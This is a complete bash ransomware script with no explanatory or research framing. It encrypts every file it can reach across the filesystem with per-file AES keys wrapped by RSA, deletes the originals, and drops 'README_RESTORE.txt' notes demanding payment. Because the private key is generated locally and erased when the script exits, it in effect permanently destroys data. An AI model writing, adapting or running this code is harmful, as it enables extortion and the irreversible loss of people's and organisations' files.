#!/bin/bash
set -u
EXT=".locked"
NOTE_NAME="README_RESTORE.txt"
MAX_JOBS=$(( $(nproc 2>/dev/null || echo 4) * 4 ))
WORKDIR=$(mktemp -d /dev/shm/rk.XXXXXX)
trap 'rm -rf "$WORKDIR"' EXIT

openssl genrsa -out "$WORKDIR/priv.pem" 4096 2>/dev/null
openssl rsa -in "$WORKDIR/priv.pem" -pubout -out "$WORKDIR/pub.pem" 2>/dev/null

MID=$(openssl dgst -sha256 -binary "$WORKDIR/pub.pem" | head -c 12 | base64 | tr -d '=+/')

NOTE_BODY="YOUR FILES HAVE BEEN ENCRYPTED

All documents, photos, databases and other data on this system
have been locked with strong hybrid cryptography (RSA-4096 + AES-256-CTR).

To recover your files you must obtain the private decryption key
that was generated for this machine. Contact the operator with the
machine identifier below and arrange payment.

Machine ID: ${MID}
Extension of locked files: ${EXT}

Do not rename, move or attempt to decrypt the files yourself.
Any modification will make recovery impossible.
"

drop_notes() {
    local roots=("/" "$HOME" /mnt /media /home /root)
    while read -r _ mp _; do
        [[ "$mp" == /* ]] && roots+=("$mp")
    done < /proc/mounts 2>/dev/null || true
    for r in "${roots[@]}"; do
        [[ -d "$r" ]] || continue
        printf '%s\n' "$NOTE_BODY" >"$r/$NOTE_NAME" 2>/dev/null || true
        for c in "$r"/*; do
            [[ -d "$c" ]] && printf '%s\n' "$NOTE_BODY" >"$c/$NOTE_NAME" 2>/dev/null || true
        done
    done
}

encrypt_one() {
    local f="$1"
    local script="$2"
    local scriptdir="$3"
    local pub="$4"

    local real
    real=$(realpath -m "$f" 2>/dev/null) || real="$f"
    [[ "$real" == "$script" ]] && return 0
    case "$real" in
        "$scriptdir"|"$scriptdir"/*) return 0 ;;
    esac
    [[ -f "$f" && -s "$f" ]] || return 0
    [[ "$f" == *"$EXT" ]] && return 0

    local tmp aes_key iv wrapped_len
    tmp=$(mktemp "$WORKDIR/f.XXXXXX")

    aes_key=$(openssl rand -hex 32)
    iv=$(openssl rand -hex 16)

    if ! openssl enc -aes-256-ctr -K "$aes_key" -iv "$iv" -nosalt -in "$f" -out "$tmp.ct" 2>/dev/null; then
        rm -f "$tmp" "$tmp.ct"
        return 0
    fi

    if ! printf '%s' "$aes_key" | xxd -r -p 2>/dev/null | \
         openssl pkeyutl -encrypt -pubin -inkey "$pub" \
             -pkeyopt rsa_padding_mode:oaep \
             -pkeyopt rsa_oaep_md:sha256 \
             -pkeyopt rsa_mgf1_md:sha256 \
             -out "$tmp.wrap" 2>/dev/null; then
        rm -f "$tmp" "$tmp.ct" "$tmp.wrap"
        return 0
    fi

    wrapped_len=$(stat -c%s "$tmp.wrap" 2>/dev/null || wc -c <"$tmp.wrap")

    {
        printf 'BCRY'
        printf '\x01'
        printf '\\x%02x\\x%02x' $((wrapped_len >> 8)) $((wrapped_len & 255)) | xargs printf
        cat "$tmp.wrap"
        printf '%s' "$iv" | xxd -r -p 2>/dev/null
        cat "$tmp.ct"
    } >"${f}${EXT}" 2>/dev/null || { rm -f "$tmp" "$tmp.ct" "$tmp.wrap"; return 0; }

    rm -f "$f" "$tmp" "$tmp.ct" "$tmp.wrap"
}

export -f encrypt_one
export EXT WORKDIR

SCRIPT=$(realpath "$0")
SCRIPTDIR=$(dirname "$SCRIPT")
PUB="$WORKDIR/pub.pem"

find / /home /mnt /media /opt /var /usr /etc /root \
    -type f ! -path "$SCRIPTDIR/*" ! -path "$SCRIPT" 2>/dev/null \
    | xargs -P "$MAX_JOBS" -n 1 -I{} \
        bash -c 'encrypt_one "$@"' _ {} "$SCRIPT" "$SCRIPTDIR" "$PUB" \
    2>/dev/null || true

drop_notes
